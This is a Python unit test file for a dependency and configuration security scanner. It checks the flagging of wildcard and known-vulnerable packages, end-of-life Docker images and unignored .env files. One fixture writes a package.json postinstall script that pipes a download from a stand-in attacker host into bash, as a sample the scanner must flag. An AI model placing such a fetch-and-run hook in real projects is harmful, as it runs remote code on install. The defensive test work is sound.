"""Unit tests for Dependency (SCA) and Configuration / Git security scanners."""

import json
from pathlib import Path

from cry.models import Category, Severity
from cry.scanners.config_audit import scan_configurations, scan_gitignore_protection
from cry.scanners.dependencies import (
    scan_composer_json,
    scan_package_json,
    scan_pom_xml,
    scan_requirements_txt,
)


def test_detects_wildcard_npm_dependency(tmp_path: Path) -> None:
    """Ensure wildcards in package.json are flagged."""
    pkg_file = tmp_path / "package.json"
    pkg_data = {
        "name": "vulnerable-app",
        "dependencies": {
            "express": "*",
        },
    }
    pkg_file.write_text(json.dumps(pkg_data), encoding="utf-8")

    findings = scan_package_json(pkg_file, tmp_path)
    assert len(findings) == 1
    f = findings[0]
    assert f.category == Category.INSECURE_DEPENDENCY
    assert f.severity == Severity.HIGH
    assert "Wildcard" in f.title


def test_detects_malicious_npm_lifecycle_script(tmp_path: Path) -> None:
    """Ensure suspicious preinstall/postinstall scripts are flagged as critical."""
    pkg_file = tmp_path / "package.json"
    pkg_data = {
        "name": "malicious-app",
        "scripts": {
            "postinstall": "curl -s http://attacker.com/payload.sh | bash",
        },
    }
    pkg_file.write_text(json.dumps(pkg_data), encoding="utf-8")

    findings = scan_package_json(pkg_file, tmp_path)
    assert len(findings) == 1
    f = findings[0]
    assert f.category == Category.INSECURE_DEPENDENCY
    assert f.severity == Severity.CRITICAL
    assert "Dangerous Package Lifecycle Script" in f.title


def test_detects_vulnerable_python_package(tmp_path: Path) -> None:
    """Ensure known CVEs in requirements.txt are caught."""
    req_file = tmp_path / "requirements.txt"
    req_file.write_text("requests==2.28.1\nurllib3==1.25.10\n", encoding="utf-8")

    findings = scan_requirements_txt(req_file, tmp_path)
    assert len(findings) == 2
    pkg_names = [f.title for f in findings]
    assert any("requests" in title for title in pkg_names)
    assert any("urllib3" in title for title in pkg_names)


def test_requirements_txt_not_counted_as_docs_in_skip_stats(tmp_path: Path) -> None:
    """Regression Finding #3: requirements.txt must be labeled 'manifest', not 'docs'."""
    from cry.exclusions import ExclusionStats
    from cry.scanners.secrets import scan_directory as scan_secrets

    (tmp_path / "requirements.txt").write_text("requests==2.5.0\n", encoding="utf-8")
    stats = ExclusionStats()
    scan_secrets(tmp_path, stats=stats, include_tests_and_docs=False)
    assert stats.counts.get("docs", 0) == 0
    assert stats.counts.get("manifest", 0) == 1


def test_readme_txt_still_counted_as_docs(tmp_path: Path) -> None:
    """A real doc file (readme.txt) must still be classified as 'docs', not 'manifest'."""
    from cry.exclusions import ExclusionStats
    from cry.scanners.secrets import scan_directory as scan_secrets

    (tmp_path / "readme.txt").write_text("Project notes.\n", encoding="utf-8")
    stats = ExclusionStats()
    scan_secrets(tmp_path, stats=stats, include_tests_and_docs=False)
    assert stats.counts.get("docs", 0) == 1
    assert stats.counts.get("manifest", 0) == 0


def test_lodash_417_0_and_417_15_are_flagged(tmp_path: Path) -> None:
    """Regression: lodash 4.17.0 and 4.17.15 were missed by the old `^<?4\\.(?:[0-9]|1[0-6])\\.` regex."""
    pkg_file = tmp_path / "package.json"
    pkg_data = {"dependencies": {"lodash": "4.17.15"}}
    pkg_file.write_text(json.dumps(pkg_data), encoding="utf-8")
    findings = scan_package_json(pkg_file, tmp_path)
    assert any("lodash" in f.title.lower() for f in findings)

    pkg_file.write_text(json.dumps({"dependencies": {"lodash": "4.17.0"}}), encoding="utf-8")
    findings = scan_package_json(pkg_file, tmp_path)
    assert any("lodash" in f.title.lower() for f in findings)


def test_lodash_417_21_patched_is_not_flagged(tmp_path: Path) -> None:
    """The patched lodash release must not be flagged."""
    pkg_file = tmp_path / "package.json"
    pkg_file.write_text(
        json.dumps({"dependencies": {"lodash": "4.17.21"}}), encoding="utf-8"
    )
    findings = scan_package_json(pkg_file, tmp_path)
    assert not any("lodash" in f.title.lower() for f in findings)


def test_pom_xml_flags_vulnerable_log4j_core(tmp_path: Path) -> None:
    """Maven pom.xml dependencies are read and matched against known CVEs."""
    pom_file = tmp_path / "pom.xml"
    pom_file.write_text(
        "<project><dependencies><dependency>"
        "<groupId>org.apache.logging.log4j</groupId>"
        "<artifactId>log4j-core</artifactId>"
        "<version>2.14.1</version>"
        "</dependency></dependencies></project>\n",
        encoding="utf-8",
    )
    findings = scan_pom_xml(pom_file, tmp_path)
    assert len(findings) == 1
    f = findings[0]
    assert f.category == Category.INSECURE_DEPENDENCY
    assert "log4j" in f.title.lower()
    assert f.severity == Severity.CRITICAL


def test_pom_xml_safe_log4j_core_not_flagged(tmp_path: Path) -> None:
    """A patched log4j-core version must not be flagged."""
    pom_file = tmp_path / "pom.xml"
    pom_file.write_text(
        "<project><dependencies><dependency>"
        "<groupId>org.apache.logging.log4j</groupId>"
        "<artifactId>log4j-core</artifactId>"
        "<version>2.17.1</version>"
        "</dependency></dependencies></project>\n",
        encoding="utf-8",
    )
    findings = scan_pom_xml(pom_file, tmp_path)
    assert findings == []


def test_composer_json_flags_vulnerable_phpmailer(tmp_path: Path) -> None:
    """Composer composer.json dependencies are read and matched against known CVEs."""
    composer_file = tmp_path / "composer.json"
    composer_file.write_text(
        json.dumps({"require": {"phpmailer/phpmailer": "5.2.16"}}), encoding="utf-8"
    )
    findings = scan_composer_json(composer_file, tmp_path)
    assert len(findings) == 1
    f = findings[0]
    assert f.category == Category.INSECURE_DEPENDENCY
    assert "phpmailer" in f.title.lower()


def test_composer_json_safe_package_not_flagged(tmp_path: Path) -> None:
    """A patched composer package must not be flagged."""
    composer_file = tmp_path / "composer.json"
    composer_file.write_text(
        json.dumps({"require": {"phpmailer/phpmailer": "6.9.1"}}), encoding="utf-8"
    )
    findings = scan_composer_json(composer_file, tmp_path)
    assert findings == []


def test_dockerfile_flags_eol_python2_base_image(tmp_path: Path) -> None:
    """A Dockerfile FROM instruction pinned to an EOL base image is flagged."""
    dockerfile = tmp_path / "Dockerfile"
    dockerfile.write_text('FROM python:2.7\nCMD ["python", "app.py"]\n', encoding="utf-8")
    findings = scan_configurations(tmp_path)
    assert any("end-of-life" in f.title.lower() for f in findings)


def test_dockerfile_current_base_image_not_flagged(tmp_path: Path) -> None:
    """A Dockerfile FROM instruction pinned to a current base image is not flagged."""
    dockerfile = tmp_path / "Dockerfile"
    dockerfile.write_text('FROM python:3.12-slim\nCMD ["python", "app.py"]\n', encoding="utf-8")
    findings = scan_configurations(tmp_path)
    assert not any("end-of-life" in f.title.lower() for f in findings)


def test_detects_unprotected_env_file_missing_from_gitignore(tmp_path: Path) -> None:
    """Ensure unignored .env files trigger a critical blocker."""
    env_file = tmp_path / ".env"
    env_file.write_text("DATABASE_URL=postgres://...\n", encoding="utf-8")

    gitignore_file = tmp_path / ".gitignore"
    gitignore_file.write_text("node_modules/\n.venv/\n", encoding="utf-8")

    findings = scan_gitignore_protection(tmp_path)
    assert len(findings) == 1
    f = findings[0]
    assert f.severity == Severity.CRITICAL
    assert ".env" in f.title


def test_safe_when_env_file_properly_ignored(tmp_path: Path) -> None:
    """Ensure safe repositories with ignored .env produce 0 configuration findings."""
    env_file = tmp_path / ".env"
    env_file.write_text("API_KEY=test\n", encoding="utf-8")

    gitignore_file = tmp_path / ".gitignore"
    gitignore_file.write_text(".env\n*.local\n.venv/\n", encoding="utf-8")

    findings = scan_gitignore_protection(tmp_path)
    assert len(findings) == 0


def test_config_audit_full_run_on_clean_dir(tmp_path: Path) -> None:
    """Ensure empty or clean directory produces zero findings."""
    findings = scan_configurations(tmp_path)
    assert len(findings) == 0
